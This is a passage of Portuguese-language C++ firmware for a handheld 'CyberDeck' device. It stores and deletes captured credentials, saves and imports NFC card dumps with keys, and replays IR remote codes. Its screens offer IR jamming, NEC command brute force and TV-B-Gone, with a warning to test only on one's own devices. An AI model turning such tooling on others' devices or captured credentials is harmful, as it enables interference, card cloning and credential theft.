    if (f.longa) { credFiltroAnexa(f, &c, 1); if (c == '\n') f.longa = false; continue; }
    if (f.n >= credstore::LINHA_MAX) {
      credFiltroAnexa(f, f.linha, f.n); f.n = 0; f.longa = true;
      credFiltroAnexa(f, &c, 1); if (c == '\n') f.longa = false; continue;
    }
    f.linha[f.n++] = c;
    if (c != '\n') continue;
    Credencial r = {};
    bool apagar = credstore::analisa(f.linha, f.n - 1, r) && credMesma(r, f.alvo);
    if (!apagar) credFiltroAnexa(f, f.linha, f.n);
    f.n = 0;
  }
  return !f.erro;
}
static bool credApaga(const Credencial &alvo) {
  if (!alvo.salva) return true;
  static const char *ORIG = "/cyberdeck/credenciais/capturas.jsonl", *TMP = "/cyberdeck/credenciais/.apagar";
  CredFiltro f; f.alvo = alvo;
  const char *e = penIniciaSessao();
  if (!e && !usbPrepara()) e = "falha ao abrir o pendrive";
  if (!e && !usbGrava(TMP, nullptr, 0)) e = "falha ao preparar exclusão";
  bool existia = true;
  if (!e && !usbLerBlocos(ORIG, credFiltroRecebe, &f)) {
    if (usbUltimoErro() == FR_NO_FILE) existia = false; else e = "falha ao ler credenciais";
  }
  if (!e && existia && f.n) {                       // ultima linha sem \n
    Credencial r = {};
    bool apagar = credstore::analisa(f.linha, f.n, r) && credMesma(r, alvo);
    if (!apagar) { credFiltroAnexa(f, f.linha, f.n); credFiltroAnexa(f, "\n", 1); }
  }
  if (!e && f.erro) e = "falha ao regravar credenciais";
  if (!e && existia) {
    if (!f.bytes) { usbRemove(ORIG); usbRemove(TMP); }
    else if (!usbSubstitui(TMP, ORIG)) e = "falha ao concluir exclusão";
  } else if (!e) usbRemove(TMP);
  e = penTerminaSessao(e); credErro = e ? e : "";
  Serial.printf("credencial: %s\n", e ? e : "apagada do pendrive");
  return !e;
}
static size_t nfcDumpBytes(const NfcGuardado &g) {
  if (!g.dump) return 0;
  size_t n = g.paginas ? (size_t)g.paginas * 4 : (size_t)g.blocos * 16;
  return min(n, (size_t)nfcstore::MAX_DUMP);
}
static bool nfcPersiste() {
  static const char *ARQ = "/cyberdeck/nfc/cartoes.bin";
  size_t total = nfcstore::CABECALHO;
  for (uint8_t k = 0; k < nfcQtd; k++) { int j = nfcIndicePorOrdem(k); if (j >= 0) total += nfcstore::FIXO + nfcDumpBytes(nfcGuardados[j]); }
  uint8_t *buf = nullptr;
  if (total > 32768) { nfcErro = "cartões NFC excedem 32 KB"; return false; }
  buf = (uint8_t *)ps_malloc(total); if (!buf) buf = (uint8_t *)malloc(total);
  if (!buf) { nfcErro = "sem memória para salvar NFC"; return false; }
  uint8_t *p = buf + nfcstore::escreveCabecalho(buf, total, nfcQtd);
  for (uint8_t k = 0; k < nfcQtd; k++) {
    int j = nfcIndicePorOrdem(k); const NfcGuardado &g = nfcGuardados[j];
    nfcstore::Registro r = {}; r.c = g.c; r.blocos = g.blocos; r.paginas = g.paginas;
    r.setoresTotal = g.setoresTotal; r.setoresOk = g.setoresOk; r.quando = g.quando; r.tipoB = g.tipoB;
    memcpy(r.chave, g.chave, sizeof r.chave);
    size_t dn = nfcDumpBytes(g), wn = nfcstore::escreveRegistro(r, g.dump, dn, p, total - (size_t)(p - buf));
    if (!wn) { free(buf); nfcErro = "falha ao montar cartões NFC"; return false; }
    p += wn;
  }
  const char *e = penIniciaSessao();
  if (!e && !usbPrepara()) e = "falha ao abrir o pendrive";
  if (!e) {
    if (nfcQtd) { if (!usbGravaAtomica(ARQ, buf, total)) e = "falha ao salvar cartões NFC"; }
    else if (!usbRemove(ARQ) && usbUltimoErro() != FR_NO_FILE) e = "falha ao apagar cartões NFC";
  }
  free(buf);
  e = penTerminaSessao(e); nfcErro = e ? e : "";
  if (!e) nfcCarregado = true;
  Serial.printf("nfc: %s\n", e ? e : nfcQtd ? "cartões salvos no pendrive" : "lista de cartões apagada");
  return !e;
}
static void nfcCarrega() {
  if (nfcCarregado || nfcQtd) return;
  static const char *ARQ = "/cyberdeck/nfc/cartoes.bin";
  uint8_t *buf = nullptr; size_t n = 0; bool existia = true;
  const char *e = penIniciaSessao();
  if (!e && !usbPrepara()) e = "falha ao abrir o pendrive";
  if (!e && !usbTamanho(ARQ, n)) { if (usbUltimoErro() == FR_NO_FILE) existia = false; else e = "falha ao abrir cartões NFC"; }
  if (!e && existia && (!n || n > 32768)) e = "arquivo NFC inválido";
  if (!e && existia) {
    buf = (uint8_t *)ps_malloc(n); if (!buf) buf = (uint8_t *)malloc(n);
    size_t lidos = 0;
    if (!buf) e = "sem memória para cartões NFC";
    else if (!usbLer(ARQ, buf, n, lidos) || lidos != n) e = "falha ao ler cartões NFC";
  }
  if (!e && existia) {
    uint8_t qtd = 0; size_t pos = 0;
    if (!nfcstore::leCabecalho(buf, n, qtd, pos)) e = "arquivo NFC inválido";
    else {
      NfcGuardado temp[NFC_MAX_GUARDADOS] = {}; bool ok = true;
      for (uint8_t k = 0; k < qtd && ok; k++) {
        nfcstore::Registro r; const uint8_t *dump = nullptr; uint16_t dn = 0;
        if (!nfcstore::leRegistro(buf, n, pos, r, dump, dn)) { ok = false; break; }
        NfcGuardado &g = temp[k]; g.c = r.c; g.blocos = r.blocos; g.paginas = r.paginas;
        g.setoresTotal = r.setoresTotal; g.setoresOk = r.setoresOk; g.quando = r.quando; g.tipoB = r.tipoB;
        memcpy(g.chave, r.chave, sizeof g.chave);
        if (dn) {
          g.dump = (uint8_t *)ps_malloc(dn); if (!g.dump) g.dump = (uint8_t *)malloc(dn);
          if (!g.dump) { ok = false; break; }
          memcpy(g.dump, dump, dn);
        }
      }
      if (!ok) { for (uint8_t k = 0; k < qtd; k++) free(temp[k].dump); e = "arquivo NFC inválido"; }
      else {
        memset(nfcGuardados, 0, sizeof nfcGuardados);
        for (uint8_t k = 0; k < qtd; k++) nfcGuardados[qtd - 1 - k] = temp[k];
        nfcPos = qtd % NFC_MAX_GUARDADOS; nfcQtd = qtd;
      }
    }
  }
  free(buf);
  e = penTerminaSessao(e);
  if (e) nfcErro = e; else { nfcErro = ""; nfcCarregado = true; }
  Serial.printf("nfc: %u cartões%s%s\n", (unsigned)nfcQtd, e ? ", " : "", e ? e : "");
}
static void nfcRemoveIdx(int idx);
static void nfcResultado(bool ok, bool uid, const char *titulo, const char *detalhe);
static bool nfcExportaArquivo(int idx, char *nomeArq, size_t nomeCap, char *erro, size_t erroCap) {
  if (idx < 0 || idx >= NFC_MAX_GUARDADOS || !nfcQtd) { snprintf(erro, erroCap, "cartão não encontrado"); return false; }
  const NfcGuardado &g = nfcGuardados[idx];
  nfcstore::Registro r = {}; r.c = g.c; r.blocos = g.blocos; r.paginas = g.paginas;
  r.setoresTotal = g.setoresTotal; r.setoresOk = g.setoresOk; r.quando = g.quando; r.tipoB = g.tipoB;
  memcpy(r.chave, g.chave, sizeof r.chave);
  size_t dn = nfcDumpBytes(g);
  if (!nfcstore::nomeArquivo(g.c, nomeArq, nomeCap)) { snprintf(erro, erroCap, "UID inválido para arquivo"); return false; }
  char caminho[80]; snprintf(caminho, sizeof caminho, "/cyberdeck/nfc/%s", nomeArq);
  size_t cap = nfcstore::CABECALHO + nfcstore::FIXO + dn;
  uint8_t *buf = (uint8_t *)malloc(cap);
  if (!buf) { snprintf(erro, erroCap, "sem memória para exportar"); return false; }
  size_t total = nfcstore::escreveArquivoUnico(r, g.dump, dn, buf, cap);
  if (!total) { free(buf); snprintf(erro, erroCap, "cartão fora do formato .nfc"); return false; }
  const char *e = penIniciaSessao();
  if (!e && !usbPrepara()) e = "falha ao abrir o pendrive";
  if (!e && !usbGravaAtomica(caminho, buf, total)) e = "falha ao gravar o arquivo";
  e = penTerminaSessao(e);
  free(buf);
  if (e) { snprintf(erro, erroCap, "%s", e); Serial.printf("nfc: exportar %s falhou: %s\n", nomeArq, e); return false; }
  Serial.printf("nfc: exportado %s (%u bytes) em %s\n", nomeArq, (unsigned)total, caminho);
  return true;
}
static void nfcImportaSelecionado() {
  if (!penItens || penSel < 0 || penSel >= penN) return;
  if (!nfcCarregado) nfcCarrega();
  const size_t n = (size_t)penItens[penSel].tam;
  const size_t minN = nfcstore::CABECALHO + nfcstore::FIXO;
  const size_t maxN = minN + nfcstore::MAX_DUMP;
  char erro[96] = "";
  if (n < minN || n > maxN) snprintf(erro, sizeof erro, "arquivo .nfc com tamanho inválido");
  uint8_t *buf = nullptr;
  if (!erro[0]) {
    buf = (uint8_t *)malloc(n);
    if (!buf) snprintf(erro, sizeof erro, "sem memória para importar");
  }
  if (!erro[0]) {
    const char *e = penIniciaSessao();
    if (!e && !penLeSelecionado(buf, n)) e = "falha ao ler o arquivo do pendrive";
    e = penTerminaSessao(e);
    if (e) snprintf(erro, sizeof erro, "%s", e);
  }
  nfcstore::Registro r = {}; const uint8_t *dump = nullptr; uint16_t dn = 0;
  if (!erro[0] && !nfcstore::leArquivoUnico(buf, n, r, dump, dn)) snprintf(erro, sizeof erro, "arquivo .nfc inválido");
  uint8_t *copia = nullptr;
  if (!erro[0] && dn) {
    copia = (uint8_t *)ps_malloc(dn); if (!copia) copia = (uint8_t *)malloc(dn);
    if (!copia) snprintf(erro, sizeof erro, "sem memória para guardar o cartão");
    else memcpy(copia, dump, dn);
  }
  free(buf);
  if (erro[0]) {
    Serial.printf("nfc: importar falhou: %s\n", erro);
    nfcResultaPara = PEN_DETALHE;
    nfcResultado(false, false, "Importação falhou", erro);
    return;
  }
  for (uint8_t k = 0; k < nfcQtd; k++) {          // mesmo UID: substitui o guardado
    int j = nfcIndicePorOrdem(k);
    if (j >= 0 && nfcp::igual(nfcGuardados[j].c, r.c)) { nfcRemoveIdx(j); break; }
  }
  int i = nfcPos;
  if (nfcGuardados[i].dump) free(nfcGuardados[i].dump);
  NfcGuardado g = {}; g.c = r.c; g.blocos = r.blocos; g.paginas = r.paginas;
  g.setoresTotal = r.setoresTotal; g.setoresOk = r.setoresOk; g.quando = r.quando; g.tipoB = r.tipoB;
  memcpy(g.chave, r.chave, sizeof g.chave); g.dump = copia;
  nfcGuardados[i] = g;
  nfcPos = (nfcPos + 1) % NFC_MAX_GUARDADOS; if (nfcQtd < NFC_MAX_GUARDADOS) nfcQtd++;
  bool salvo = nfcPersiste();
  char u[30], det[120]; nfcp::hex(r.c, u);
  if (salvo) snprintf(det, sizeof det, "UID %s (%s) importado e salvo no pendrive.", u, nfcp::tipo(r.c));
  else snprintf(det, sizeof det, "UID %s importado, mas %s", u, nfcErro[0] ? nfcErro : "falha ao salvar no pendrive");
  Serial.printf("nfc: importado %s (%s), %s\n", u, nfcp::tipo(r.c), salvo ? "salvo" : "so' memoria");
  nfcResultaPara = NFC;
  nfcResultado(salvo, false, salvo ? "Cartão importado" : "Importado só na memória", det);
}
static void nfcRemoveIdx(int idx) {
  if (idx < 0 || idx >= NFC_MAX_GUARDADOS || !nfcQtd) return;
  if (nfcGuardados[idx].dump) { free(nfcGuardados[idx].dump); nfcGuardados[idx].dump = nullptr; }
  NfcGuardado tmp[NFC_MAX_GUARDADOS]; uint8_t q = 0;
  for (uint8_t k = 0; k < nfcQtd; k++) { int j = nfcIndicePorOrdem(k); if (j == idx || j < 0) continue; tmp[q++] = nfcGuardados[j]; }
  memset(nfcGuardados, 0, sizeof nfcGuardados);
  for (uint8_t k = 0; k < q; k++) nfcGuardados[q - 1 - k] = tmp[k];
  nfcPos = q % NFC_MAX_GUARDADOS; nfcQtd = q;
}
static bool nfcApaga(int idx) {
  if (idx < 0 || idx >= NFC_MAX_GUARDADOS || !nfcQtd) return false;
  nfcRemoveIdx(idx); pagina = 0; nfcSel = -1; nfcApagando = false;
  return nfcPersiste();
}
static int paginasIr() { return max(1, ((int)irQtd + irPorPag - 1) / irPorPag); }
static bool irPersiste() {
  static const char *ARQ = "/cyberdeck/ir/capturas.txt";
  const size_t CAP = 32768;
  char *buf = nullptr; size_t n = 0;
  if (irQtd) {
    buf = (char *)ps_malloc(CAP); if (!buf) buf = (char *)malloc(CAP);
    if (!buf) { irErro = "sem memória para salvar IR"; return false; }
    for (uint8_t i = 0; i < irQtd; i++) {
      size_t k = irstore::codifica(irSalvos[i], buf + n, CAP - n);
      if (!k) { free(buf); irErro = "controles IR excedem o formato"; return false; }
      n += k;
    }
  }
  const char *e = penIniciaSessao();
  if (!e && !usbPrepara()) e = "falha ao abrir o pendrive";
  if (!e) {
    if (irQtd) { if (!usbGravaAtomica(ARQ, buf, n)) e = "falha ao salvar controles IR"; }
    else if (!usbRemove(ARQ) && usbUltimoErro() != FR_NO_FILE) e = "falha ao apagar controles IR";
  }
  free(buf);
  e = penTerminaSessao(e); irErro = e ? e : "";
  if (!e) irCarregado = true;
  Serial.printf("ir: %s\n", e ? e : irQtd ? "controles salvos no pendrive" : "lista IR apagada");
  return !e;
}
static void irCarrega() {
  if (irCarregado || irQtd) return;
  static const char *ARQ = "/cyberdeck/ir/capturas.txt";
  uint8_t *buf = nullptr; size_t n = 0; bool existia = true;
  const char *e = penIniciaSessao();
  if (!e && !usbPrepara()) e = "falha ao abrir o pendrive";
  if (!e && !usbTamanho(ARQ, n)) { if (usbUltimoErro() == FR_NO_FILE) existia = false; else e = "falha ao abrir controles IR"; }
  if (!e && existia && n > 32768) e = "arquivo IR muito grande";
  if (!e && existia && n) {
    buf = (uint8_t *)ps_malloc(n); if (!buf) buf = (uint8_t *)malloc(n);
    size_t lidos = 0;
    if (!buf) e = "sem memória para controles IR";
    else if (!usbLer(ARQ, buf, n, lidos) || lidos != n) e = "falha ao ler controles IR";
    else {
      size_t ini = 0;
      for (size_t i = 0; i <= n && irQtd < irstore::MAX_CAPTURAS; i++) {
        if (i < n && buf[i] != '\n') continue;
        if (i > ini) { irstore::Captura c = {}; if (irstore::analisa((const char *)buf + ini, i - ini, c)) irSalvos[irQtd++] = c; }
        ini = i + 1;
      }
    }
  }
  free(buf);
  e = penTerminaSessao(e);
  if (e) irErro = e; else { irErro = ""; irCarregado = true; }
  Serial.printf("ir: %u controles%s%s\n", (unsigned)irQtd, e ? ", " : "", e ? e : "");
}
static void irGuarda(const irstore::Captura &c) {
  if (irQtd && irstore::igual(irSalvos[0], c)) { irSalvos[0].quando = millis(); return; }
  int pos = -1;
  for (uint8_t i = 0; i < irQtd; i++) if (irstore::igual(irSalvos[i], c)) { pos = i; break; }
  if (pos >= 0) {
    for (int j = pos; j > 0; j--) irSalvos[j] = irSalvos[j - 1];
  } else {
    int q = min((int)irQtd, (int)irstore::MAX_CAPTURAS - 1);
    for (int j = q; j > 0; j--) irSalvos[j] = irSalvos[j - 1];
    irQtd = (uint8_t)min((int)irQtd + 1, (int)irstore::MAX_CAPTURAS);
  }
  irSalvos[0] = c; irSalvos[0].quando = millis();
  pagina = 0;
  irPersiste();
}
static void irGuardaNec(uint16_t endereco, uint8_t comando) {
  irstore::Captura c = {}; c.tipo = irstore::NEC; c.endereco = endereco; c.comando = comando;
  irGuarda(c);
}
static void irGuardaBruto(const irn::Pulso *p, size_t n) {
  if (!p || n < 1) return;
  irstore::Captura c = {}; c.tipo = irstore::BRUTO; c.n = (uint8_t)min((size_t)irstore::MAX_RAW, n);
  for (uint8_t i = 0; i < c.n; i++) { c.pulso[i][0] = p[i].low; c.pulso[i][1] = p[i].high; }
  irGuarda(c);
}
static void irApagaSel() {
  if (irSel < 0 || irSel >= (int)irQtd) return;
  for (int j = irSel; j + 1 < (int)irQtd; j++) irSalvos[j] = irSalvos[j + 1];
  irQtd--; irSel = -1; irApagando = false; pagina = 0;
  irPersiste();
}
static void desenhaIrModulos() {
  static const ItemCat IT[] = {
    {"Aprender", "grava de um controle", "IR", B_IR_APRENDE, 0, 0},
    {"Comandos salvos", "repetir/apagar", "IR", B_IR_SALVOS, 0, 0},
    {"Descobrir", "força bruta NEC", "IR", B_IR_DESCOBRE, 1, 1},
    {"Bloquear", "jammer IR", "IR", B_IR_JAMMER, 1, 2},
    {"Desligar TVs", "TV-B-Gone", "IR", B_IR_TVGONE, 0, 0},
  };
  desenhaGradeCat("INFRAVERMELHO", IT, 5);
}
static void desenhaIrAtaques() {
  cabeca("Ataques IR", C_IR);
  acao({8, 54, 304, 42}, "Descobrir comandos", B_IR_DESCOBRE, OLHO);
  acao({8, 104, 304, 42}, "Bloquear controles", B_IR_JAMMER, OLHO);
  acao({8, 154, 304, 42}, "Desligar TVs", B_IR_TVGONE, OLHO);
  centro(F_P, "teste somente nos seus aparelhos", 160, 214, MUDO);
}
static void desenhaIrDescobre(uint32_t ms) {
  char t[48]; cabeca("Descobrir comandos", C_IR);
  centro(F_P, "para controles do tipo NEC", 160, 34, MUDO);
  escreve(F_P, "endereço", 12, 60, MUDO);
  campoBotao({112, 56, 200, 30}, irDescEnderecoTxt, "0000", B_IR_DESCOBRE_CAMPO);
  if (irDescAtivo) {
    snprintf(t, sizeof t, "comando %02X · %u/256", (unsigned)(irDescComando - 1), (unsigned)irDescComando);
    centro(F_G, t, 160, 110, TEXTO);
  } else if (irDescFalha) centro(F_P, "use 4 dígitos de 0-9 e A-F", 160, 110, OLHO);
  else if (irDescTotal >= 256) centro(F_G, "todos os 256 comandos enviados", 160, 110, OK);
  else centro(F_P, "envia os comandos e observa o aparelho", 160, 110, MUDO);
  acao({8, 196, 304, 40}, irDescAtivo ? "parar" : "iniciar", B_IR_DESCOBRE_INICIA, irDescAtivo ? OLHO : C_IR);
}
static void desenhaIrAprender(uint32_t ms) {
  char t[40]; cabeca("Aprender comando", C_IR);
  if (!irCanal) {  centro(F_G, "Falha no receptor", 160, 70, TEXTO); centro(F_P, "receptor em IO39", 160, 98, MUDO); return; }
  centro(F_G, "Aponte o controle", 160, 44, TEXTO);
  centro(F_P, "e aperte um botão", 160, 66, MUDO);
  centro(F_P, "NEC ou outro protocolo", 160, 88, MUDO);
  snprintf(t, sizeof t, "%lu transições", (unsigned long)irTransicoes); centro(F_P, t, 160, 116, MUDO);
  centro(F_P, "receptor (S) · IO39", 160, 150, MUDO);
}
static void desenhaIrLista(uint32_t ms) {
  char t[40]; cabeca("Controles salvos", C_IR);
  if (!irQtd) {
    centro(F_G, "nenhum controle salvo", 160, 96, TEXTO);
    centro(F_P, irErro[0] ? irErro : "aprenda um controle primeiro", 160, 124, irErro[0] ? OLHO : MUDO);
    acao({8, 196, 304, 40}, "aprender", B_IR_APRENDE, C_IR); return;
  }
  if (pagina >= paginasIr()) pagina = 0;
  for (int i = 0; i < irPorPag; i++) {
    int idx = pagina * irPorPag + i; if (idx >= (int)irQtd) break;
    const irstore::Captura &c = irSalvos[idx]; int y = 24 + i * 46;
    botoes.push_back({{8, y, 304, 44}, B_IR_ITEM + i}); if (apertado == B_IR_ITEM + i) bloco(8, y, 304, 43, PAINEL);
    char nm[24]; nomeGet(irHash(c), nm, sizeof nm);
    if (c.tipo == irstore::NEC) {
      if (nm[0]) escreve(F_G, nm, 12, y + 5, TEXTO, 256); else { snprintf(t, sizeof t, "endereço %04X", (unsigned)c.endereco); escreve(F_G, t, 12, y + 5, TEXTO, 256); }
      snprintf(t, sizeof t, "comando %02X", (unsigned)c.comando); escreve(F_P, t, 12, y + 24, MUDO);
      direita(F_P, "NEC", 308, y + 15, MUDO);
    } else {
      escreve(F_G, nm[0] ? nm : "sinal bruto", 12, y + 5, TEXTO, 256);
      snprintf(t, sizeof t, "%u pulsos", (unsigned)c.n); escreve(F_P, t, 12, y + 24, MUDO);
      direita(F_P, "OUTRO", 308, y + 15, MUDO);
    }
    bloco(12, y + 45, 296, 1, BORDA);
  }
  if (paginasIr() > 1) {
    acao({8, 196, 196, 40}, "aprender", B_IR_APRENDE, C_IR);
    snprintf(t, sizeof t, "mais %d/%d", pagina + 1, paginasIr()); acao({210, 196, 102, 40}, t, B_MAIS, C_IR);
  } else acao({8, 196, 304, 40}, "aprender outro", B_IR_APRENDE, C_IR);
}
static void desenhaIrDetalhe(uint32_t ms) {
  if (irSel < 0 || irSel >= (int)irQtd) { cabeca("Controle IR", C_IR); centro(F_G, "controle não encontrado", 160, 110, TEXTO); return; }
  const irstore::Captura &c = irSalvos[irSel]; char t[36]; bool nec = c.tipo == irstore::NEC;
  if (irApagando) {
    cabeca("Apagar controle?", C_IR);
    centro(F_G, "Apagar este controle?", 160, 42, TEXTO);
    if (nec) {
      snprintf(t, sizeof t, "endereço %04X", (unsigned)c.endereco); centro(F_G, t, 160, 70, TEXTO);
      snprintf(t, sizeof t, "comando %02X", (unsigned)c.comando); centro(F_P, t, 160, 90, MUDO);
    } else {
      centro(F_G, "sinal bruto", 160, 70, TEXTO);
      snprintf(t, sizeof t, "%u pulsos", (unsigned)c.n); centro(F_P, t, 160, 90, MUDO);
    }
    centro(F_P, "remove também do pendrive", 160, 116, MUDO);
    acao({8, 196, 150, 40}, "não", B_IR_CANCELA, MUDO);
    acao({162, 196, 150, 40}, "apagar", B_IR_APAGA_OK, OLHO); return;
  }
  cabeca(nec ? "Controle IR" : "Sinal bruto", C_IR);
  { char nm[24]; nomeGet(irHash(c), nm, sizeof nm); if (nm[0]) centro(F_G, nm, 160, 64, TEXTO); direita(F_P, "renomear", 308, 26, OK); botoes.push_back({{228, 20, 84, 24}, B_RENOMEAR}); }
  if (nec) {
    centro(F_G, "NEC capturado", 160, 86, TEXTO);
    snprintf(t, sizeof t, "endereço %04X", (unsigned)c.endereco); centro(F_G, t, 160, 112, TEXTO);
    snprintf(t, sizeof t, "comando %02X", (unsigned)c.comando); centro(F_G, t, 160, 134, TEXTO);
  } else {
    centro(F_G, "Sinal capturado", 160, 86, TEXTO);
    centro(F_G, "protocolo desconhecido", 160, 112, TEXTO);
    snprintf(t, sizeof t, "%u pulsos", (unsigned)c.n); centro(F_P, t, 160, 134, MUDO);
  }
  if (irTxFalha) centro(F_P, "falha ao emitir", 160, 160, OLHO);
  else if (irTxCanal) centro(F_P, "enviando…", 160, 160, MUDO);
  else centro(F_P, "emisor IO38 · 38 kHz", 160, 160, MUDO);
  acao({8, 196, 150, 40}, "apagar", B_IR_APAGA, OLHO);
  acao({162, 196, 150, 40}, irTxCanal ? "enviando…" : "repetir", B_IR_ENVIA, C_IR, !irTxCanal);
}
static void desenhaIrJammer(uint32_t ms) {
  cabeca("Bloquear controles", C_IR);
  centro(F_G, "Interferência infravermelha", 160, 44, TEXTO);
  centro(F_P, "sinais contínuos na frequência dos controles", 160, 72, MUDO);
  if (irJammerFalha) centro(F_P, "falha ao emitir", 160, 110, OLHO);
  else if (irJammerAtivo) { char t[32]; snprintf(t, sizeof t, "%lu rajadas", (unsigned long)irJammerTotal); centro(F_P, t, 160, 110, MUDO); }
  else centro(F_P, "impede comandos enquanto o teste estiver ativo", 160, 110, MUDO);
  acao({8, 196, 304, 40}, irJammerAtivo ? "parar" : "iniciar ataque", B_IR_JAMMER, irJammerAtivo ? OLHO : C_IR);
}
static void desenhaIrTvGone(uint32_t ms) {
  char t[48]; cabeca("Desligar TVs", C_IR);
  centro(F_G, "Códigos comuns de energia", 160, 44, TEXTO);
  centro(F_P, "aponte para a TV e acompanhe a marca", 160, 70, MUDO);
  if (irTvFalha) centro(F_P, "falha ao emitir", 160, 108, OLHO);
  else if (irTvAtivo) {
    const irtv::Codigo &c = irtv::CODIGOS[irTvUltimo];
    centro(F_G, c.nome, 160, 104, TEXTO);
    snprintf(t, sizeof t, "%lu envios · %d códigos", (unsigned long)irTvTotal, irtv::total()); centro(F_P, t, 160, 126, MUDO);
  } else centro(F_P, "Samsung · LG · Sony · Philips · Panasonic", 160, 108, MUDO);
  acao({8, 196, 304, 40}, irTvAtivo ? "parar" : "iniciar", B_IR_TVGONE, irTvAtivo ? OLHO : C_IR);
}
// trilha espacial: strip fina na borda esquerda abaixo do cabeca, largura cresce por nivel
static void desenhaMonitor() {
  cabeca("Monitor WiFi", C_WIFI); char t[64];
  if (otawifi::modoEstacao && WiFi.status() == WL_CONNECTED && otawifi::ip[0]) {
    centro(F_G, "Conectado na rede", 160, 28, TEXTO);
    snprintf(t, sizeof t, "http://%s/", otawifi::ip); centro(F_G, t, 160, 56, C_WIFI);
    centro(F_P, "ou http://cyberdeck.local/", 160, 78, MUDO);
    centro(F_P, "eventos ao vivo no navegador", 160, 98, APAGADO);
    snprintf(t, sizeof t, "chave: %s", otawifi::chave); centro(F_P, t, 160, 116, MUDO);
    acao({8, 140, 304, 32}, "Operações na rede", B_LEITURA_ABRE, C_WIFI);
    acao({8, 196, 304, 36}, "desligar", B_MONITOR_PARA, OLHO);
  } else if (otawifi::modoEstacao && otawifi::iniciandoEstacao) {
    centro(F_G, "Conectando…", 160, 54, TEXTO);
    if (otawifi::estacaoSsid[0]) centro(F_P, otawifi::estacaoSsid, 160, 82, MUDO);
    if (otawifi::estacaoProx) { snprintf(t, sizeof t, "nova tentativa em %lu s", (unsigned long)max((int32_t)0, (int32_t)(otawifi::estacaoProx - millis()) / 1000)); centro(F_P, t, 160, 104, MUDO); }
    else centro(F_P, "verificando a rede", 160, 104, MUDO);
    acao({8, 198, 304, 38}, "cancelar", B_MONITOR_PARA, OLHO);
  } else if (otawifi::modoEstacao && otawifi::estacaoQueda) {
    centro(F_G, "Wi-Fi caiu", 160, 48, OLHO);
    if (otawifi::estacaoSsid[0]) centro(F_P, otawifi::estacaoSsid, 160, 76, MUDO);
    centro(F_P, "reconectando sozinho…", 160, 102, C_AJUSTES);
    acao({8, 198, 304, 38}, "desligar", B_MONITOR_PARA, OLHO);
  } else {
    if (otawifi::erro[0]) centro(F_G, otawifi::erro, 160, 50, OLHO); else centro(F_G, "Nao conectou", 160, 50, OLHO);
    centro(F_P, "configure pelo AP CyberDeck_OTA:", 160, 84, MUDO);
    centro(F_P, "Atualizar por WiFi e abra /wifi", 160, 106, MUDO);
    acao({8, 198, 304, 38}, "tentar de novo", B_MONITOR, C_WIFI);
  }
}
static void bateriaDuracao(char *out, size_t cap, uint32_t s) {
  snprintf(out, cap, "%luh%02lumin", (unsigned long)(s / 3600), (unsigned long)((s / 60) % 60));
}
static void desenhaBateria() {
  cabeca("Bateria", C_AJUSTES); char t[110], d[32]; int pct = bateriaPct();
  if (pct < 0) snprintf(t, sizeof t, "--"); else snprintf(t, sizeof t, "~%d%%", pct);
  centro(F_L, t, 160, 26, pct >= 0 ? OK : APAGADO);
  if (batPendente) {
    centro(F_G, "Houve um reboot ou descarga", 160, 62, TEXTO);
    bateriaDuracao(d, sizeof d, batUltimaS); snprintf(t, sizeof t, "tempo anterior: %s", d); centro(F_P, t, 160, 90, MUDO);
    if (bat::descargaValida(batUltimaS)) {
      centro(F_P, "validar só se a bateria descarregou", 160, 112, OLHO);
      acao({8, 194, 150, 38}, "descartar", B_BAT_DESCARTA, MUDO); acao({162, 194, 150, 38}, "validar", B_BAT_VALIDA, C_AJUSTES);
    } else {
      centro(F_P, "amostra curta: não entra na média", 160, 112, OLHO);
      acao({8, 194, 304, 38}, "descartar", B_BAT_DESCARTA, MUDO);
    }
    return;
  }
  bateriaDuracao(d, sizeof d, bateriaDecorrido());
  centro(F_G, batAtivo ? "Medindo carga cheia" : "Ciclo parado", 160, 60, TEXTO);
  if (batAtivo) { snprintf(t, sizeof t, "tempo atual: %s", d); centro(F_P, t, 160, 82, MUDO); }
  if (batMediaS) {
    bateriaDuracao(d, sizeof d, batMediaS); snprintf(t, sizeof t, "média: %s · %u descargas", d, (unsigned)batCal.n); centro(F_P, t, 160, 104, MUDO);
    char a[16], b[16], c[16], e[16]; bateriaDuracao(a, sizeof a, batCal.duracao[0]); bateriaDuracao(b, sizeof b, batCal.duracao[1]);
    bateriaDuracao(c, sizeof c, batCal.duracao[2]); bateriaDuracao(e, sizeof e, batCal.duracao[3]);
    snprintf(t, sizeof t, "%s · %s · %s · %s", batCal.n > 0 ? a : "-", batCal.n > 1 ? b : "-", batCal.n > 2 ? c : "-", batCal.n > 3 ? e : "-"); centro(F_P, t, 160, 122, APAGADO);
  } else centro(F_P, "complete uma descarga para calibrar", 160, 104, MUDO);
  acao({8, 194, 304, 38}, batAtivo ? "reiniciar carga cheia" : "iniciar carga cheia", B_BAT_INICIA, C_AJUSTES);
}
static void desenhaEnergia() {
  if (energiaConfirma) {
    cabeca("Desligar preparado", OLHO);
    centro(F_G, "Religa por reset ou power bank", 160, 40, TEXTO);
    textoQuebradoPalavras(F_P, "Wi-Fi e BLE desconectam. Eventos em RAM serão perdidos; o ciclo da bateria continua.", 12, 74, 296, 3, 18, MUDO);
    acao({8, 194, 148, 38}, "cancelar", B_ENERGIA_CANCELA, MUDO);
    acao({164, 194, 148, 38}, "desligar", B_ENERGIA_CONFIRMA, OLHO, podeDesligarPreparado());
    return;
  }
  cabeca("Energia", C_AJUSTES);
  centro(F_G, "Descanso após 60 s na Home", 160, 32, TEXTO);
  centro(F_P, wifiConectado() ? "conectado: Modem-sleep" : "offline: Light sleep", 160, 62, MUDO);
  textoQuebradoPalavras(F_P, "O painel entra em SLPIN. O backlight depende de circuito externo.", 12, 90, 296, 2, 18, MUDO);
  if (!podeDesligarPreparado()) centro(F_P, "pare as operações antes", 160, 140, OLHO);
  acao({8, 194, 304, 38}, "desligar preparado", B_ENERGIA_DESLIGA, C_AJUSTES, podeDesligarPreparado());
}
static void profundidade() {
  static const uint8_t NIV[] = {0, 1, 2, 3, 2, 3, 3, 2, 2, 1, 2, 1, 1, 1, 2, 2, 3, 2, 2, 2, 2, 2, 1, 1, 2, 3, 3, 2, 2, 1, 2, 2, 2, 2, 2, 2, 2, 3, 2, 3, 3, 3, 3, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 1, 2, 2, 2, 2, 2, 2, 3, 2, 3, 2, 2, 1, 0, 1, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 1, 2, 2, 2};   // profundidade por tela (sempre OLHO vermelho sangue, coerente com o olho)
